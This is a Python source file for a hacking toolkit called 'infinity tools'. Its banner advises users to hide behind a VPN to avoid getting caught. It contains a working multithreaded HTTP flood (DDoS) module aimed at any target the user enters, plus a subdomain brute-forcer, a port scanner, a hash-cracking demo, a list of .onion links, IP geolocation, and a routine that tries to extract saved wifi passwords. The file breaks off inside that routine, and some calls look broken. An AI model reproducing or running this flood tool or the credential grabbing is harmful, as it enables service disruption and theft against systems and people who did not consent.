import sys
import socket
import threading
import time
import hashlib
import random
import string
import os
import json
import urllib.request
import urllib.error
import webbrowser
import re
import subprocess
from concurrent.futures import ThreadPoolExecutor, as_completed

# Check for required library
try:
    import dns.resolver
except ImportError:
    print("ERROR: Missing required library 'dnspython'.")
    print("Please install it by running: pip install dnspython")
    sys.exit(1)

# --- Configuration & Colors ---
class Colors:
    RED = '\033[91m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    BLUE = '\033[94m'
    MAGENTA = '\033[95m'
    CYAN = '\033[96m'
    WHITE = '\033[97m'
    RESET = '\033[0m'
    BOLD = '\033[1m'
    # Aliases for consistency in code
    FAIL = '\033[91m'
    WARNING = '\033[93m'

ASCII_ART = f"""
{Colors.RED}░▒▓█▓▒░▒▓███████▓▒░░▒▓████████▓▒░▒▓█▓▒░▒▓███████▓▒░░▒▓█▓▒░▒▓████████▓▒░▒▓████████▓▒░▒▓█▓▒░░▒▓█▓▒░▒▓███████▓▒░░▒▓███████▓▒░  
░▒▓█▓▒░▒▓█▓▒░░▒▓█▓▒░▒▓█▓▒░      ░▒▓█▓▒░▒▓█▓▒░░▒▓█▓▒░▒▓█▓▒░  ░▒▓█▓▒░   ░▒▓█▓▒░      ░▒▓█▓▒░░▒▓█▓▒░▒▓█▓▒░░▒▓█▓▒░▒▓█▓▒░░▒▓█▓▒░ 
░▒▓█▓▒░▒▓█▓▒░░▒▓█▓▒░▒▓█▓▒░      ░▒▓█▓▒░▒▓█▓▒░░▒▓█▓▒░▒▓█▓▒░  ░▒▓█▓▒░   ░▒▓█▓▒░       ░▒▓█▓▒▒▓█▓▒░░▒▓█▓▒░░▒▓█▓▒░▒▓█▓▒░░▒▓█▓▒░ 
░▒▓█▓▒░▒▓█▓▒░░▒▓█▓▒░▒▓██████▓▒░ ░▒▓█▓▒░▒▓█▓▒░░▒▓█▓▒░▒▓█▓▒░  ░▒▓█▓▒░   ░▒▓██████▓▒░  ░▒▓█▓▒▒▓█▓▒░░▒▓███████▓▒░░▒▓█▓▒░░▒▓█▓▒░ 
░▒▓█▓▒░▒▓█▓▒░░▒▓█▓▒░▒▓█▓▒░      ░▒▓█▓▒░▒▓█▓▒░░▒▓█▓▒░▒▓█▓▒░  ░▒▓█▓▒░   ░▒▓█▓▒░        ░▒▓█▓▓█▓▒░ ░▒▓█▓▒░      ░▒▓█▓▒░░▒▓█▓▒░ 
░▒▓█▓▒░▒▓█▓▒░░▒▓█▓▒░▒▓█▓▒░      ░▒▓█▓▒░▒▓█▓▒░░▒▓█▓▒░▒▓█▓▒░  ░▒▓█▓▒░   ░▒▓█▓▒░        ░▒▓█▓▓█▓▒░ ░▒▓█▓▒░      ░▒▓█▓▒░░▒▓█▓▒░ 
░▒▓█▓▒░▒▓█▓▒░░▒▓█▓▒░▒▓█▓▒░      ░▒▓█▓▒░▒▓█▓▒░░▒▓█▓▒░▒▓█▓▒░  ░▒▓█▓▒░   ░▒▓████████▓▒░  ░▒▓██▓▒░  ░▒▓█▓▒░      ░▒▓█▓▒░░▒▓█▓▒░ 
                                                                                                                    
                                                                                                                    
{Colors.CYAN}⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⠔⡿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠹⡒⢄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⡖⠁⣸⠃⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣧⠈⢳⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⡟⠀⠀⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀  ⁶⁶⁶⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢻⡄⠀⢹⣆⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⡿⠀⠀⢠⡗⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⡇⠀⠀⢻⡆⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣾⠁⠀⠀⢸⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⡇⠀⠀⠈⣯⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢰⡞⠀⠀⠀⠈⢻⡀⠀⠀⠀⠀⠀⣀⣤⡴⠶⠞⠛⠛⠛⠛⠛⠻⠶⢶⣤⣀⠀⠀⠀⠀⠀⠀⣿⠃⠀⠀⠀⢸⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⡇⠀⠀⠀⠀⠘⣷⡀⠀⣀⡴⢛⡉⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠉⡛⢦⣄⠀⠀⣼⠇⠀⠀⠀⠀⢸⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢰⡀⠀⠀⠀⠀⠀⠈⠳⣾⣭⢤⣄⠘⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠃⢀⡤⣈⣷⠞⠃⠀⠀⠀⠀⠀⢸⡇⠀⠀⠀⡄⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⢷⡀⠀⠈⣿⠀⠀⠀⠀⠀⠀⠀⠀⠈⢉⡏⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⡍⠀⠀⠀⠀⠀⠀⠀⣼⠃⠀⠀⡜⡇⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⣇⠱⣄⠀⠸⣧⠀⠀⠀⠀⠀⠄⣀⣀⣼⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢷⣀⣀⠠⠀⠀⠀⠀⣰⠇⠀⢀⠞⢰⠃⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢿⠀⠈⢦⡀⠘⢷⣄⠀⢀⣀⡀⣀⡼⠃⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⢷⣀⣀⡀⢀⠀⣠⡼⠋⢀⡴⠁⠀⣹⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠸⡄⠑⡀⠉⠢⣀⣿⠛⠒⠛⠛⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠉⠛⠛⠒⠋⢻⣀⠴⠋⢀⠄⢀⡇⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢣⠀⠈⠲⢄⣸⡇⠀⠀⠀⠠⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢔⠀⠀⠀⠘⣏⣀⠔⠁⠂⡸⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠘⡄⠀⠀⠀⠉⢻⡄⠀⠀⠁⠀⠀⠀⠀⠀⠀⠀⠀⠃⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⡾⠋⠀⠀⠀⢠⠇⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⢶⠀⠀⠀⢀⡿⠀⠤⣄⣀⠀⠀⠀⠀⠀⠀⠀⠀⢠⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⡠⠤⠀⢾⡀⠀⠀⠀⡴⠎⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⢦⡀⣸⠇⠀⠀⠀⠈⠹⡑⠲⠤⣀⡀⠀⠀⢸⠀⠀⠀⠀⠀⠀⠀⣀⡤⠖⢊⠍⠃⠀⠀⠀⠘⣧⢀⡤⠊⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠉⣿⠀⠀⠀⠀⠀⠀⠈⠒⢤⠤⠙⠗⠦⠼⠀⠀⠀⠠⠴⠺⠟⠤⡤⠔⠁⠀⠀⠀⠀⠀⠀⢸⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠻⣦⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⠟⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⢳⣄⠀⠀⡑⢯⡁⠀⠀⠀⠀⠀⠇⠀⠀⠀⠰⠀⠀⠀⠀⠀⢈⡩⢋⠀⠀⢠⡾⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢻⡆⠀⠈⠀⠻⢦⠀⠀⠀⡰⠀⠀⠀⠀⠀⢇⠀⠀⠀⡠⡛⠀⠁⠀⢰⡿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⣇⠀⠀⠀⠀⢡⠑⠤⣀⠈⢢⠀⠀⠀⡴⠃⣀⠤⠊⡄⠀⠀⠀⠀⢸⠇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⢶⣄⠀⠀⠀⠳⠀⢀⠉⠙⢳⠀⡜⠉⠁⡀⠀⠼⠀⠀⠀⣠⡴⠛⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠻⣦⠀⠘⣆⠐⠐⠌⠂⠚⠀⠡⠊⠀⢠⠃⠀⣠⠞⠉⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠘⣧⠠⠈⠢⣄⡀⠀⠀⠀⢀⣀⠴⠃⠀⣴⠇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⢦⡁⠐⠀⠈⠉⠁⠈⠁⠀⠒⢀⡴⠛⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⣦⠀⠀⠀⠀⠀⠀⠀⣰⠟⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠘⢧⣄⣀⣀⣀⣀⣼⠃⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠉⠉⠉⠉⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀{Colors.RESET}
"""

def print_banner():
    print(ASCII_ART)
    print(f"{Colors.RED}{Colors.BOLD}infinity tools{Colors.RESET}")
    print(f"{Colors.CYAN}made by: discarnation/faintify{Colors.RESET}")
    print(f"{Colors.YELLOW}have fun using this!{Colors.RESET}")
    print(f"{Colors.RED}warning: use a vpn, like mullvad, to stay safe on NOT get caught.{Colors.RESET}")
    print("-" * 80)

# --- MODULE 1: DNS & OSINT ---
def resolve_dns_records(target):
    print(f"\n{Colors.BLUE}[+] resolving dns records for: {target}{Colors.RESET}")
    record_types = ['A', 'MX', 'NS', 'TXT', 'CNAME', 'SOA']
    found = False
    for record_type in record_types:
        try:
            answers = dns.resolver.resolve(target, record_type)
            found = True
            print(f"{Colors.GREEN}[+] {record_type} records found:{Colors.RESET}")
            for rdata in answers:
                print(f"    {rdata}")
        except dns.resolver.NoAnswer:
            pass
        except dns.resolver.NXDOMAIN:
            print(f"{Colors.FAIL}[-] domain does not exist.{Colors.RESET}")
            return
        except Exception as e:
            print(f"{Colors.FAIL}[-] error resolving {record_type}: {e}{Colors.RESET}")
    if not found:
        print(f"{Colors.WARNING}[!] no public records found for the requested types.{Colors.RESET}")

def find_subdomains(target):
    print(f"\n{Colors.BLUE}[+] starting subdomain brute-force for: {target}{Colors.RESET}")
    print(f"{Colors.WARNING}[!] using small demo wordlist. expand for real use.{Colors.RESET}")
    wordlist = ["www", "mail", "ftp", "admin", "login", "test", "dev", "staging", "api", "blog", "support", "help", "secure", "vpn", "remote", "webmail"]
    found_subdomains = []
    print(f"{Colors.CYAN}scanning {len(wordlist)} common subdomains...{Colors.RESET}")
    
    def check_sub(sub):
        full = f"{sub}.{target}"
        try:
            dns.resolver.resolve(full, 'A')
            return full
        except:
            return None

    with ThreadPoolExecutor(max_workers=20) as executor:
        futures = {executor.submit(check_sub, sub): sub for sub in wordlist}
        for future in as_completed(futures):
            res = future.result()
            if res:
                found_subdomains.append(res)
                print(f"{Colors.GREEN}[+] FOUND: {res}{Colors.RESET}")
    
    if not found_subdomains:
        print(f"{Colors.WARNING}[!] no subdomains found.{Colors.RESET}")
    else:
        print(f"{Colors.GREEN}[+] total found: {len(found_subdomains)}{Colors.RESET}")

def check_email_security(target):
    print(f"\n{Colors.BLUE}[+] checking email security (spf/dmarc) for: {target}{Colors.RESET}")
    try:
        answers = dns.resolver.resolve(target, 'TXT')
        spf_found = False
        for rdata in answers:
            record = rdata.to_text()
            if "spf" in record.lower():
                spf_found = True
                print(f"{Colors.GREEN}[+] spf record: {record}{Colors.RESET}")
                if "-all" in record: print(f"{Colors.GREEN}[!] policy: strict (-all). safe.{Colors.RESET}")
                elif "~all" in record: print(f"{Colors.WARNING}[!] policy: soft fail (~all). risky.{Colors.RESET}")
                else: print(f"{Colors.FAIL}[!] policy: weak/unknown.{Colors.RESET}")
        if not spf_found:
            print(f"{Colors.FAIL}[-] no spf record. vulnerable.{Colors.RESET}")
    except:
        print(f"{Colors.FAIL}[-] no txt records. vulnerable.{Colors.RESET}")

    try:
        answers = dns.resolver.resolve(f"_dmarc.{target}", 'TXT')
        for rdata in answers:
            record = rdata.to_text()
            if "dmarc" in record.lower():
                print(f"{Colors.GREEN}[+] dmarc record: {record}{Colors.RESET}")
                if "p=reject" in record: print(f"{Colors.GREEN}[!] policy: reject. safe.{Colors.RESET}")
                elif "p=none" in record: print(f"{Colors.FAIL}[!] policy: none. vulnerable.{Colors.RESET}")
    except:
        print(f"{Colors.FAIL}[-] no dmarc record. vulnerable.{Colors.RESET}")

def osint_gathering(target):
    print(f"\n{Colors.BLUE}[+] osint gathering for: {target}{Colors.RESET}")
    try:
        ip = socket.gethostbyname(target)
        print(f"{Colors.GREEN}[+] ip address: {ip}{Colors.RESET}")
        try:
            rev = socket.gethostbyaddr(ip)
            print(f"{Colors.GREEN}[+] reverse dns: {rev[0]}{Colors.RESET}")
        except:
            print(f"{Colors.WARNING}[!] reverse dns failed.{Colors.RESET}")
    except:
        print(f"{Colors.FAIL}[-] could not resolve target.{Colors.RESET}")

# --- MODULE 2: REAL DDoS Tool ---
def ddos_tool():
    print(f"\n{Colors.RED}{Colors.BOLD}--- real http flood tool ---{Colors.RESET}")
    print(f"{Colors.YELLOW}warning: this sends REAL traffic. only use on servers you own or have permission to test.{Colors.RESET}")
    print(f"{Colors.YELLOW}legal disclaimer: unauthorized use may violate laws like the CFAA (USA).{Colors.RESET}")
    
    target = input("target ip or domain: ").strip()
    if not target:
        print(f"{Colors.FAIL}[-] target required.{Colors.RESET}")
        return

    try:
        ip = socket.gethostbyname(target)
        print(f"[+] resolved {target} to {ip}")
    except socket.gaierror:
        print(f"{Colors.FAIL}[-] could not resolve target. check the domain/ip.{Colors.RESET}")
        return

    try:
        port = int(input("target port (default 80): ") or "80")
        thread_count = int(input("number of threads (e.g., 100): "))
        duration = int(input("duration in seconds: "))
    except ValueError:
        print(f"{Colors.FAIL}[-] invalid input. numbers only.{Colors.RESET}")
        return

    print(f"\n{Colors.RED}[!] initiating attack on {target}:{port}{Colors.RESET}")
    print(f"[!] using {thread_count} threads for {duration} seconds.")
    print("[!] press ctrl+c in terminal to stop early if needed.")
    print("-" * 50)

    attack_active = True
    request_count = 0
    lock = threading.Lock()

    def create_flood_thread():
        nonlocal request_count, attack_active
        while attack_active:
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(2)
                s.connect((ip, port))
                user_agents = [
                    "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
                    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)",
                    "Mozilla/5.0 (X11; Linux x86_64)"
                ]
                ua = random.choice(user_agents)
                request = f"GET / HTTP/1.1\r\nHost: {target}\r\nUser-Agent: {ua}\r\nConnection: Keep-Alive\r\n\r\n"
                for _ in range(10):
                    if not attack_active: break
                    s.send(request.encode('utf-8'))
                    with lock:
                        request_count += 1
                s.close()
            except Exception as e:
                pass

    threads = []
    start_time = time.time()

    try:
        for i in range(thread_count):
            t = threading.Thread(target=create_flood_thread)
            t.daemon = True
            threads.append(t)
            t.start()
            print(f"[+] thread {i} started")

        time.sleep(duration)
    except KeyboardInterrupt:
        print("\n[!] attack stopped by user.")
    finally:
        attack_active = False
        elapsed = time.time() - start_time
        print(f"\n{Colors.GREEN}[+] attack finished.{Colors.RESET}")
        print(f"[i] total requests sent: {request_count}")
        if elapsed > 0:
            print(f"[i] average requests per second: {request_count / elapsed:.2f}")
        else:
            print("[i] duration too short to calculate stats.")

# --- MODULE 3: Password Tools ---
def password_tools():
    print(f"\n{Colors.CYAN}--- password stuff ---{Colors.RESET}")
    print("1. generate hash (md5/sha1/sha256)")
    print("2. crack hash (demo - use hashcat for real work)")
    print("3. back")
    choice = input("select: ")
    
    if choice == '1':
        text = input("enter text to hash: ")
        print(f"md5: {hashlib.md5(text.encode()).hexdigest()}")
        print(f"sha1: {hashlib.sha1(text.encode()).hexdigest()}")
        print(f"sha256: {hashlib.sha256(text.encode()).hexdigest()}")
    elif choice == '2':
        target_hash = input("enter target hash (md5 only for demo): ")
        print(f"{Colors.WARNING}[!] using small demo wordlist. real cracking requires massive lists and hashcat.{Colors.RESET}")
        wordlist = ['password', '123456', 'admin', 'letmein', 'qwerty', 'secret', 'root', 'test']
        found = False
        for word in wordlist:
            if hashlib.md5(word.encode()).hexdigest() == target_hash:
                print(f"{Colors.GREEN}[+] cracked! password is: {word}{Colors.RESET}")
                found = True
                break
        if not found:
            print(f"{Colors.FAIL}[-] password not found in demo wordlist. try hashcat or john the ripper.{Colors.RESET}")

# --- MODULE 4: DARK WEB EXPLORER ---
def dark_web_explorer():
    print(f"\n{Colors.CYAN}--- dark web links ---{Colors.RESET}")
    
    # VPN Check Simulation (Checking for Tor proxy)
    print("checking for tor proxy...")
    time.sleep(1)
    try:
        # Attempt to connect to a known Tor check service via proxy (simulated check)
        # In reality, without a real proxy setup in the OS, this will fail or show real IP
        ip = urllib.request.urlopen('https://api.ipify.org').read().decode('utf8')
        if "127.0.0.1" not in ip and "10." not in ip:
            print(f"\n{Colors.RED}WARNING: you are NOT using a VPN or Tor!{Colors.RESET}")
            print(f"your real ip is visible: {ip}")
            print("accessing dark web links without tor will NOT work and is dangerous.")
            confirm = input("do you really want to continue without protection? (yes/no): ")
            if confirm.lower() != 'yes':
                print("aborting. stay safe.")
                return
        else:
            print("tor proxy detected (maybe). proceeding.")
    except:
        print("could not verify connection status. assume you are exposed.")
        confirm = input("do you really want to continue without protection? (yes/no): ")
        if confirm.lower() != 'yes':
            print("aborting.")
            return

    print("\nhello user. this is discarnation. i want you to know these things:")
    print("1. you could get arrested with a bad OR even without a vpn.")
    print("2. u can get virusses, which can destroy this computer/pc.")
    print("\nknow that, toodles!")
    
    input("\n[press enter to continue if you read this and dont care maybe but alright]")
    
    print("\nloading categories...")
    time.sleep(1)
    
    categories = {
        "1": {"name": "populair", "links": ["http://expyuzz4wqqyqhjn.onion/", "http://hpy3m4bdfnkcjfta.onion/"]},
        "2": {"name": "wellknown", "links": ["http://zqktlwi4fecvo6ri.onion/", "http://dduc7bqa5x6w4k4y.onion/"]},
        "3": {"name": "safe", "links": ["http://protonmailrmez3lotccipshtkleegetolb73fuirgj7r4o4vfu7ozyd.onion/", "http://torproject.org/"]},
        "4": {"name": "unsafe", "links": ["http://exampleunsafe.onion/", "http://suspiciouslink.onion/"]},
        "5": {"name": "not catorized", "links": ["http://random.onion/", "http://unknown.onion/"]}
    }
    
    print("\navailable categories:")
    for key, value in categories.items():
        print(f"{key}. {value['name']}")
        
    choice = input("\nselect a category number: ")
    
    if choice in categories:
        cat_name = categories[choice]["name"]
        links = categories[choice]["links"]
        print(f"\nloading links for '{cat_name}'...")
        time.sleep(1)
        print("\nfound links:")
        for i, link in enumerate(links):
            print(f"{i+1}. {link}")
            
        sel = input("\nenter the number of the link to visit (or 0 to cancel): ")
        if sel != '0' and sel.isdigit() and int(sel) <= len(links):
            target_url = links[int(sel)-1]
            print(f"\nattempting to open {target_url}...")
            print(f"{Colors.YELLOW}NOTE: You need Tor Browser installed and running for .onion links to work.{Colors.RESET}")
            try:
                webbrowser.open(target_url)
                print("opened in browser. if it doesn't load, you don't have Tor configured.")
            except Exception as e:
                print(f"failed to open: {e}")
        else:
            print("cancelled.")
    else:
        print("invalid category.")

# --- MODULE 5: NEW OSINT TOOLS ---

def phone_lookup():
    print(f"\n{Colors.CYAN}--- phone number lookup ---{Colors.RESET}")
    print("note: real phone lookup requires paid apis. this generates search dorks.")
    number = input("enter phone number: ")
    print(f"\nsearching for {number}...")
    print(f"1. google search: https://www.google.com/search?q={urllib.parse.quote(number)}")
    print(f"2. truecaller (manual check required)")
    print(f"3. facebook search (manual check required)")
    print("opening google search...")
    webbrowser.open(f"https://www.google.com/search?q={urllib.parse.quote(number)}")

def ip_to_coords():
    print(f"\n{Colors.CYAN}--- ip to coordinates ---{Colors.RESET}")
    ip = input("enter ip address: ")
    try:
        # Using a free API for IP geolocation (ipapi.co)
        url = f"http://ipapi.co/{ip}/json/"
        req = urllib.request.Request(url, headers={'User-Agent': 'Mozilla/5.0'})
        with urllib.request.urlopen(req, timeout=5) as response:
            data = json.loads(response.read().decode())
            
            if 'error' in data or 'reason' in data:
                print(f"{Colors.FAIL}[-] error: {data.get('reason', 'unknown error')}{Colors.RESET}")
                return

            lat = data.get('latitude')
            lon = data.get('longitude')
            city = data.get('city', 'Unknown')
            region = data.get('region', 'Unknown')
            country = data.get('country_name', 'Unknown')
            
            if lat and lon:
                print(f"{Colors.GREEN}[+] location found:{Colors.RESET}")
                print(f"    city: {city}, {region}, {country}")
                print(f"    coordinates: {lat}, {lon}")
                print(f"    isp: {data.get('org', 'Unknown')}")
                
                map_url = f"https://www.google.com/maps?q={lat},{lon}"
                print(f"\n{Colors.CYAN}[+] opening map location...{Colors.RESET}")
                webbrowser.open(map_url)
            else:
                print(f"{Colors.FAIL}[-] no location data found for this IP.{Colors.RESET}")
    except urllib.error.URLError:
        print(f"{Colors.FAIL}[-] network error. could not reach geolocation service.{Colors.RESET}")
    except Exception as e:
        print(f"{Colors.FAIL}[-] error: {e}{Colors.RESET}")

def lookup_ip_info():
    print(f"\n{Colors.CYAN}--- ip info lookup ---{Colors.RESET}")
    target = input("enter ip or domain: ")
    try:
        ip = socket.gethostbyname(target)
        print(f"{Colors.GREEN}[+] resolved to ip: {ip}{Colors.RESET}")
        print(f"\n{Colors.YELLOW}note: for detailed whois, use command line 'whois' tool.{Colors.RESET}")
        # Reusing the logic from ip_to_coords but without prompting for IP again
        print(f"{Colors.CYAN}[+] Attempting geolocation for {ip}...{Colors.RESET}")
        try:
            url = f"http://ipapi.co/{ip}/json/"
            req = urllib.request.Request(url, headers={'User-Agent': 'Mozilla/5.0'})
            with urllib.request.urlopen(req, timeout=5) as response:
                data = json.loads(response.read().decode())
                if 'error' not in data and 'reason' not in data:
                    lat = data.get('latitude')
                    lon = data.get('longitude')
                    city = data.get('city', 'Unknown')
                    region = data.get('region', 'Unknown')
                    country = data.get('country_name', 'Unknown')
                    if lat and lon:
                        print(f"{Colors.GREEN}[+] location found:{Colors.RESET}")
                        print(f"    city: {city}, {region}, {country}")
                        print(f"    coordinates: {lat}, {lon}")
                        print(f"    isp: {data.get('org', 'Unknown')}")
                        map_url = f"https://www.google.com/maps?q={lat},{lon}"
                        print(f"\n{Colors.CYAN}[+] opening map location...{Colors.RESET}")
                        webbrowser.open(map_url)
                    else:
                        print(f"{Colors.FAIL}[-] no location data found for this IP.{Colors.RESET}")
                else:
                    print(f"{Colors.FAIL}[-] error: {data.get('reason', 'unknown error')}{Colors.RESET}")
        except Exception as e2:
            print(f"{Colors.FAIL}[-] geolocation failed: {e2}{Colors.RESET}")
            
    except socket.gaierror:
        print(f"{Colors.FAIL}[-] could not resolve target.{Colors.RESET}")

def port_scanner():
    print(f"\n{Colors.CYAN}--- port scanner ---{Colors.RESET}")
    target = input("enter target ip/domain: ")
    print(f"{Colors.WARNING}[!] scanning common ports only. full scans take too long and are noisy.{Colors.RESET}")
    
    # Common ports to scan
    ports = [21, 22, 23, 25, 53, 80, 110, 143, 443, 445, 3306, 3386, 8080]
    
    def scan_port(port):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.5)
            result = s.connect_ex((target, port))
            s.close()
            if result == 0:
                return port
            return None
        except:
            return None

    print(f"scanning {len(ports)} common ports on {target}...")
    open_ports = []
    
    with ThreadPoolExecutor(max_workers=50) as executor:
        futures = {executor.submit(scan_port, port): port for port in ports}
        for future in as_completed(futures):
            res = future.result()
            if res:
                open_ports.append(res)
                print(f"{Colors.GREEN}[+] port {res} is OPEN{Colors.RESET}")
    
    if open_ports:
        print(f"\n{Colors.GREEN}[+] scan complete. {len(open_ports)} open ports found.{Colors.RESET}")
    else:
        print(f"\n{Colors.WARNING}[!] no open ports found on common ports.{Colors.RESET}")

def wifi_info():
    print(f"\n{Colors.CYAN}--- wifi info ---{Colors.RESET}")
    print("attempting to retrieve saved wifi passwords (requires admin/root)...")
    if os.name == 'nt':  # Windows
        try:
            # Run netsh command to show profiles
            data = subprocess.check_output(['netsh', 'wifi', 'show', 'profiles']).decode('utf-8', errors="ignore")
            # Better regex for profiles
